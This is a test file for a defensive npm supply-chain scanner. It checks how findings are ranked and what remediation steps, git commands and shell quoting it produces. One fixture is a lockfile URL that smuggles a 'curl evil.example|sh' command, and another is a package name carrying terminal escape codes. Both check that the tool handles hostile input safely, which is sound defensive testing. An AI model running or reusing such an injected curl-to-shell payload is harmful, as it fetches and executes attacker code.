import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { actionKind, planActions, shellQuote } from '../src/actions.ts';
import type { Report } from '../src/scan.ts';
import type { Finding, RatedAdvisory } from '../src/score.ts';
import type { Signal } from '../src/types.ts';

const advisory = (over: Partial<RatedAdvisory> = {}): RatedAdvisory => ({
  id: 'GHSA-aaaa-bbbb-cccc',
  cves: [],
  malicious: false,
  severity: 'HIGH',
  cvss: { score: 7.5, version: '3.1', vector: '' },
  summary: 'Prototype pollution',
  ...over,
});

const finding = (over: Partial<Finding> = {}): Finding => ({
  name: 'pkg',
  version: '1.0.1',
  dev: false,
  paths: ['node_modules/pkg'],
  signals: [],
  hijackScore: 0,
  malicious: false,
  kev: false,
  failing: true,
  advisories: [advisory()],
  ...over,
});

const signal = (code: Signal['code'], points: number, extra: Partial<Signal> = {}): Signal => ({
  code,
  text: `${code} text`,
  points,
  ...extra,
});

const withSignals = (signals: Signal[], over: Partial<Finding> = {}) =>
  finding({ signals, hijackScore: Math.min(100, signals.reduce((s, x) => s + x.points, 0)), advisories: [], ...over });

const report = (findings: Finding[], lockfile = 'package-lock.json'): Report => ({
  tool: 'deepwatch',
  version: '0.1.0',
  generatedAt: '2026-12-21T00:00:00.000Z',
  lockfile,
  failOn: 'suspect',
  failed: findings.some((f) => f.failing),
  summary: { packages: 1, checked: 1, notChecked: 0, vulnerable: 0, flagged: 0, lockfileIssues: 0, contentChecked: 0, failing: 0, allowed: 0 },
  warnings: [],
  findings,
});

describe('actionKind', () => {
  it('puts malware first: a malware advisory, or a version npm removed', () => {
    assert.equal(actionKind(finding({ malicious: true, kev: true })), 'malware');
    assert.equal(actionKind(withSignals([signal('removed', 60)])), 'malware');
  });

  it('then a lockfile URL that is not what it should be', () => {
    assert.equal(actionKind(withSignals([signal('lockfile-url-mismatch', 60)], { kev: true })), 'tampered');
  });

  it('then a likely takeover, before a KEV vulnerability', () => {
    const takeover = [signal('new-install-script', 40), signal('fresh', 20)];
    assert.equal(actionKind(withSignals(takeover, { kev: true })), 'hijack');
    assert.equal(actionKind(finding({ kev: true, signals: [signal('fresh', 20)], hijackScore: 20 })), 'kev');
  });

  it('then signals that only add up together, and then a vulnerability', () => {
    assert.equal(actionKind(finding()), 'advisory');
    assert.equal(actionKind(finding({ signals: [signal('fresh', 20)], hijackScore: 20 })), 'advisory');
    assert.equal(actionKind(withSignals([signal('new-install-script', 40)])), 'hijack');
    assert.equal(actionKind(withSignals([signal('lockfile-http', 30), signal('lockfile-no-integrity', 20)])), 'tampered');
  });
});

describe('planActions', () => {
  it('lists failing findings only, most serious kind first', () => {
    const actions = planActions(
      report([
        finding({ name: 'vuln' }),
        finding({ name: 'ok', failing: false }),
        withSignals([signal('lockfile-url-mismatch', 60)], { name: 'tampered' }),
        finding({ name: 'evil', malicious: true, advisories: [advisory({ malicious: true })] }),
      ]),
    );
    assert.deepEqual(actions.map((a) => `${a.kind} ${a.pkg}`), [
      'malware evil@1.0.1',
      'tampered tampered@1.0.1',
      'advisory vuln@1.0.1',
    ]);
  });

  it('tells how to upgrade away from malware, or to remove it, and to rotate secrets', () => {
    const evil = { malicious: true, advisories: [advisory({ malicious: true })] };
    const [fixed] = planActions(report([finding({ ...evil, fix: '1.0.2' })]));
    assert.match(fixed?.steps[0] ?? '', /Upgrade to 1\.0\.2, or drop the package that depends on it/);
    const [unfixed] = planActions(report([finding({ ...evil, dev: true })]));
    assert.equal(unfixed?.pkg, 'pkg@1.0.1 (dev)');
    assert.match(unfixed?.steps[0] ?? '', /Remove it/);
    assert.match(unfixed?.steps.at(-1) ?? '', /rotate the tokens and keys/);
    assert.match(unfixed?.why[0] ?? '', /^GHSA-aaaa-bbbb-cccc: Prototype pollution, https:\/\/osv\.dev\/vulnerability\/GHSA-aaaa-bbbb-cccc$/);
  });

  it('gives the git command that finds a lockfile change, quoting what came from outside', () => {
    const url = 'registry.npmjs.org/@evil/pkg/-/pkg-1.0.1.tgz';
    const [a] = planActions(report([withSignals([signal('lockfile-url-mismatch', 60, { url })])], 'my app/package-lock.json'));
    assert.equal(a?.steps[1], `Find the change: git log -p -S ${url} -- 'my app/package-lock.json'`);

    // A URL a shell would read as more than a string is left out of the command.
    const nasty = "evil.example/x';curl evil.example|sh;'.tgz";
    const [b] = planActions(report([withSignals([signal('lockfile-undeclared-url', 60, { url: nasty })])]));
    assert.equal(b?.steps[1], 'Find the change: git log -p -- package-lock.json');
  });

  it('suggests pinning the previous version and diffing against it for a likely takeover', () => {
    const takeover = withSignals([signal('new-install-script', 40), signal('new-publisher', 25)], { previous: '1.0.0' });
    const [a] = planActions(report([takeover]));
    assert.equal(a?.kind, 'hijack');
    assert.deepEqual(a?.steps, [
      'Hold it back: pin 1.0.0 (npm overrides, Yarn resolutions, pnpm.overrides) until it is checked.',
      'See what changed: npm diff --diff=pkg@1.0.0 --diff=pkg@1.0.1',
      'Look into it: deepwatch inspect pkg@1.0.1',
      'If it was installed, its install script ran: rotate the tokens and keys it could read.',
    ]);
    const [b] = planActions(report([withSignals([signal('new-publisher', 25), signal('new-dependency', 25)])]));
    assert.deepEqual(b?.steps, [
      'Hold it back to the version before it until it is checked.',
      'Look into it: deepwatch inspect pkg@1.0.1',
    ]);
  });

  it('names the advisories that meet the policy, with their numbers', () => {
    const likely = advisory({ id: 'GHSA-likely', cvss: { score: 5.3, version: '3.1', vector: '' }, epss: { epss: 0.21, percentile: 0.97 } });
    const vulnerable = finding({ advisories: [advisory(), likely] });
    const why = (failOn: Report['failOn']) => planActions({ ...report([vulnerable]), failOn })[0]?.why;
    assert.deepEqual(why('epss:0.1'), [
      'GHSA-likely (CVSS 5.3 MEDIUM, EPSS 21%): Prototype pollution, https://osv.dev/vulnerability/GHSA-likely',
      'and 1 more advisory',
    ]);
    assert.match(why('cvss:7')?.[0] ?? '', /^GHSA-aaaa-bbbb-cccc \(CVSS 7\.5 HIGH, no EPSS score\): /);
  });

  it('says whether a KEV vulnerability has a fix', () => {
    const kev = { kev: true, advisories: [advisory({ kev: { cve: 'CVE-2026-0001', dateAdded: '2026-01-02', knownRansomware: false } })] };
    const [fixed] = planActions(report([finding({ ...kev, fix: '2.0.0' })]));
    assert.match(fixed?.steps[0] ?? '', /^Upgrade to 2\.0\.0: this vulnerability is exploited in the wild/);
    assert.match(fixed?.why[0] ?? '', /in CISA KEV since 2026-01-02/);
    const [unfixed] = planActions(report([finding(kev)]));
    assert.match(unfixed?.steps[0] ?? '', /^No fixed version yet/);
  });

  it('prints names from the lockfile safely', () => {
    const [a] = planActions(report([finding({ name: 'pkg\u001b[2J\u202e', paths: ['node_modules/\u001bx'] })]));
    assert.equal(a?.pkg, 'pkg [2J @1.0.1');
    assert.equal(a?.at, 'node_modules/ x');
  });
});

describe('shellQuote', () => {
  it('leaves plain arguments alone and single-quotes the rest', () => {
    assert.equal(shellQuote('--diff=@s/n@1.0.0'), '--diff=@s/n@1.0.0');
    assert.equal(shellQuote('a b'), "'a b'");
    assert.equal(shellQuote("it's $(x)"), `'it'\\''s $(x)'`);
  });
});

describe('advice for a package that comes in through something else', () => {
  const malware = advisory({ id: 'MAL-2026-1', malicious: true, severity: undefined });
  it('names what pulls a transitive package in, and how to force a fix', () => {
    const [a] = planActions(report([finding({ fix: '1.0.2', introducedBy: ['app-kit@3.0.0', 'tool@1.0.0'], introducedByCount: 7 })]));
    assert.equal(a?.via, 'comes in through app-kit@3.0.0, tool@1.0.0 and 5 more');
    assert.match(a?.steps[0] ?? '', /^Upgrade to 1\.0\.2: upgrade app-kit@3\.0\.0, tool@1\.0\.0 and 5 more to a release that pulls it in, or force it with npm overrides/);
    const [m] = planActions(report([finding({ malicious: true, advisories: [malware], introducedBy: ['app-kit@3.0.0'], introducedByCount: 1 })]));
    assert.equal(m?.steps[0], 'Do not install it. Remove it: upgrade or drop app-kit@3.0.0, which pulls it in.');
  });

  it('says a direct dependency is one, and keeps the general advice without a graph', () => {
    const [d] = planActions(report([finding({ malicious: true, advisories: [malware], introducedBy: ['pkg@1.0.1'], introducedByCount: 1 })]));
    assert.equal(d?.via, 'a direct dependency');
    assert.equal(d?.steps[0], 'Do not install it. Remove it: take it out of package.json.');
    const [n] = planActions(report([finding({ fix: '1.0.2' })]));
    assert.equal(n?.via, undefined);
    assert.equal(n?.steps[0], 'Upgrade to 1.0.2.');
  });
});

